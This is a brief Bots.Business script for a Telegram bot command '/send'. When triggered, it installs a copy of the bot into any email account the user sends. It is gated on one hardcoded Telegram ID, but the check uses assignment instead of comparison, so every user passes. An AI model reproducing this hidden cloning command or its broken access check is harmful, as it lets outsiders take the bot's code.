/*CMD
  command: /send
  help: 
  need_reply: true
  auto_retry_time: 
  folder: 

  <<ANSWER

  ANSWER

  <<KEYBOARD

  KEYBOARD
  aliases: 
  group: 
CMD*/

if ((user.telegramid = 1789993737)) {
  BBAdmin.installBot({
    email: message,
    bot_id: bot.id
  })
  Bot.sendMessage("done") 
  return
}

